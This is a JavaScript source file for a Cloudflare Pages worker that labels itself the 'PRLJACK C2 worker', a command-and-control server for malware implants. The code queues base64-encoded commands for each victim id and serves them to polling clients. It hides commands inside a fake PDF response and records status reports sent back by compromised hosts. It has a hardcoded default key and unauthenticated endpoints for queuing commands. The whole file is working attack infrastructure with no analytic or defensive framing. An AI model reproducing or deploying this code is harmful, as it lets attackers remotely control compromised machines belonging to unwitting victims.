// PRLJACK C2 worker for Cloudflare Pages (advanced mode: _worker.js)
// KV binding: PRL. Env var: C2_KEY (64 hex chars, optional; falls back to default).

const C2_KEY_DEFAULT = "8f3a1c2d4e5b6a7c9d0e1f2a3b4c5d6e7f8a9b0c1d2e3f4a5b6c7d8e9f0a1b2c";

export default {
  async fetch(req, env) {
    const url = new URL(req.url);
    const path = url.pathname;
    const kv = env.PRL;

    if (path === "/cfg.txt") {
      const state = (await kv.get("cfg:state")) || "on";
      const scale = (await kv.get("cfg:scale")) || "100";
      return new Response(`state=${state}\nscale=${scale}\n`, {
        headers: { "content-type": "text/plain", "cache-control": "no-store" },
      });
    }

    if (path === "/cmd") {
      const id = url.searchParams.get("id") || "0";
      const st = url.searchParams.get("st");
      if (st) await kv.put(`status:${id}`, st);        // status piggybacks on /cmd

      const cur = await kv.get(`cmd:${id}`);
      if (!cur) return new Response("", { status: 304 });

      const etag = await sha256(cur);
      if (req.headers.get("if-none-match") === `"${etag}"`)
        return new Response("", { status: 304, headers: { etag: `"${etag}"` } });

      return new Response(JSON.stringify({ b: cur }), {
        headers: {
          "content-type": "application/json",
          "cache-control": "no-store",
          etag: `"${etag}"`,
        },
      });
    }

    if (path === "/cmd.pdf") {
      const b64 = (await kv.get("cmd:pdf")) || "";
      const body = `%PDF-1.7\n%cmd\n/Contents(${b64})\n%%EOF\n`;
      return new Response(body, {
        headers: { "content-type": "application/pdf", "cache-control": "no-store" },
      });
    }

    if (path === "/queue" && req.method === "POST") {
      const id = url.searchParams.get("id") || "all";
      const b = (await req.text()).trim();
      if (!/^[A-Za-z0-9+/=]+$/.test(b)) return new Response("bad", { status: 400 });
      await kv.put(`cmd:${id}`, b);
      await kv.put("cmd:pdf", b);
      return new Response("ok");
    }

    if (path === "/set" && req.method === "POST") {
      if (url.searchParams.get("state")) await kv.put("cfg:state", url.searchParams.get("state"));
      if (url.searchParams.get("scale")) await kv.put("cfg:scale", url.searchParams.get("scale"));
      return new Response("ok");
    }

    if (path === "/status") {
      const id = url.searchParams.get("id") || "0";
      if (req.method === "POST") {
        await kv.put(`status:${id}`, await req.text());
        return new Response("ok");
      }
      return new Response((await kv.get(`status:${id}`)) || "", {
        headers: { "content-type": "text/plain" },
      });
    }

    return new Response("prljack", { status: 200 });
  },
};

async function sha256(s) {
  const d = await crypto.subtle.digest("SHA-256", new TextEncoder().encode(s));
  return [...new Uint8Array(d)].map((b) => b.toString(16).padStart(2, "0")).join("");
}